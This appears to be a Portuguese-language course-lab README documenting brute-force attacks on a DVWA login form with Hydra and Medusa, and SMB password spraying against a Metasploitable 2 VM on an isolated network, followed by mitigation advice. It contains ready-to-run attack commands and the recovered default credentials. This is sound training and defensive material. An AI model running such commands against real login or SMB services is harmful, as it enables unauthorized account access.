# Simulação de Ataques de Força Bruta e Password Spraying (Kali Linux + Metasploitable 2)

> Projeto prático desenvolvido para o desafio da **DIO**: *Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux* (`dio_medusa_kali`).

Este projeto documenta um laboratório prático de segurança ofensiva em ambiente controlado e isolado. O objetivo é simular ataques de força bruta em serviços web (**DVWA**) e *password spraying* em compartilhamentos de rede (**SMB**), validar os acessos obtidos e propor medidas práticas de prevenção e mitigação.

> [!WARNING]
> **Aviso Legal:** Todos os testes e comandos documentados neste repositório foram executados exclusivamente em um ambiente de laboratório local e isolado (rede *Host-Only*), com fins estritamente educacionais. Nunca execute esses testes em redes ou sistemas sem autorização prévia.

---

## 🛠️ Ambiente de Laboratório

* **Virtualizador:** Oracle VM VirtualBox
* **Configuração de Rede:** Rede Interna (*Host-Only Adapter* - `192.168.56.0/24`)
* **Máquina Atacante:** Kali Linux
* **Máquina Alvo:** Metasploitable 2 (`192.168.56.101`)
* **Ferramentas Utilizadas:** Nmap, SecLists, Medusa, Hydra e SMBClient

---

## ⚙️ 1. Preparação do Ambiente

Primeiro, foi instalado o pacote **SecLists** no Kali Linux para obter listas com os usuários e senhas mais utilizados, executando o comando:

```bash
sudo apt update && sudo apt install seclists
```

Em seguida, as configurações da placa de rede das máquinas virtuais (**Kali Linux** e **Metasploitable 2**) foram alteradas para a rede isolada (*Host-Only Adapter*), preparando o laboratório para a execução dos testes.

---

## 🔍 2. Reconhecimento e Enumeração

Para identificar os hosts ativos na rede interna, foi executada uma varredura de descoberta com o **Nmap**:

```bash
nmap -sn 192.168.56.0/24
```

A partir do retorno do comando, foi possível identificar o endereço IP da máquina alvo (**Metasploitable 2**): `192.168.56.101`.

Utilizei o ping -c 3 192.168.56.101 para verificar se recebia resposta da máquina alvo.
Como recebi, prossegui com o nmap para verificar portas de serviços abertas, com o seguinte comando:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
Como recebi a informação de portas com acesso como FTP e SMB, acessei o IP '192.168.56.101' no navegador para visualizar o site e abri o link 'dvwa' para ver o link de login, com o inspetor de elementos verifiquei os campos de login para planejar o ataque de força bruta.

---

## 🌐 3. Ataque de Força Bruta em Formulário Web (DVWA)

Primeiro tentei usar o medusa, mas tive muitos falsos positivos com esse código:

```bash
medusa -h 192.168.56.101 -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&login=Login' \
-m 'FAIL=Login failed' -t 6
```
Como obtive resultados falsos positivos, migrei para o hydra com o seguinte comando:

```bash
hydra -V -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt  -t 16 -m '/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed' 192.168.56.101 http-post-form
```
Com isso descobri o acesso com o usuário **admin** e a senha **password** e teste no site, conseguindo acessar o conteúdo autenticado.

---

## 📁 4. Enumeração e Password Spraying em SMB

O próximo passo é tentar o acesso ao servidor SMB com password spraying com o medusa.
Para isso utilizei o comando:
```bash
medusa -h 192.168.56.101 -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt -M smbnt -t 2 -T 50 > smb_file.txt
```
Dessa vez, para facilitar, direcionei a resposta para um arquivo de texto e verifiquei que foi encontrado o usuário **user** e senha **user**.
Para testar usei o comando:

```bash
smbclient -L 192.168.56.101 -U user
```
E quando solicitado, inseri a senha **user**.

Tendo como resposta o seguinte texto:

```bash

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        user            Disk      Home Directories
```

---

## 🛡️ 5. Medidas de Mitigação e Prevenção

Com base nas fragilidades identificadas durante o laboratório, seguem as principais medidas recomendadas para fortalecer o ambiente e prevenir acessos não autorizados:

### Gestão de Credenciais e Autenticação
* **Eliminação de credenciais padrão:** alterar imediatamente contas e senhas de fábrica (como usuários genéricos ou senhas óbvias presentes em listas públicas como a *SecLists*).
* **Política de senhas fortes:** exigir comprimento mínimo adequado, complexidade e senhas únicas por serviço, evitando reutilização de credenciais.
* **Autenticação Multifator (MFA):** adicionar uma segunda camada de verificação para impedir o acesso mesmo que a senha seja comprometida.

### Proteção de Aplicações Web
* **Limitação de tentativas (*Rate Limiting*):** restringir a quantidade de requisições de login por endereço IP e por conta em um curto intervalo de tempo.
* **Bloqueio progressivo e CAPTCHA:** implementar atrasos crescentes (*backoff*) ou desafios de verificação após falhas consecutivas de autenticação.
* **Mensagens de erro genéricas:** padronizar o retorno em caso de falha no login para não expor se o usuário existe ou não.

### Proteção do Serviço SMB (Samba)
* **Atualização e desativação de versões legadas:** manter o servidor Samba atualizado (a versão identificada no laboratório, `Samba 3.0.20`, é obsoleta) e desabilitar o protocolo SMBv1.
* **Segmentação de rede e Firewall:** restringir o acesso às portas `139` e `445` apenas às sub-redes e equipamentos estritamente autorizados.
* **Princípio do menor privilégio:** revisar permissões de cada compartilhamento, remover acessos desnecessários a diretórios sensíveis e desativar contas inativas ou genéricas.
* **Bloqueio de conta e detecção de anomalias:** configurar limites de falhas de login e alertas para múltiplas tentativas em contas diferentes vindas da mesma origem.

### Endurecimento Geral (*Hardening*) e Monitoramento
* **Redução da superfície de exposição:** desabilitar serviços e portas que não sejam essenciais para a operação do servidor (revisando periodicamente serviços como FTP, SSH, HTTP e SMB).
* **Logs centralizados e monitoramento contínuo:** registrar eventos de autenticação em servidores de log/SIEM e configurar alertas para picos de falhas de acesso.
* **Gestão de atualizações:** aplicar patches de segurança regularmente no sistema operacional e nos serviços expostos.

---

## 📚 Conclusão e Aprendizados

Foi um exercício excelente para ter maior noção de segurança. Foi possível entender que, com pouca tecnologia e tempo disponível, é possível descobrir informações sensíveis, e também entender a importância de senhas e de um sistema mais seguro.
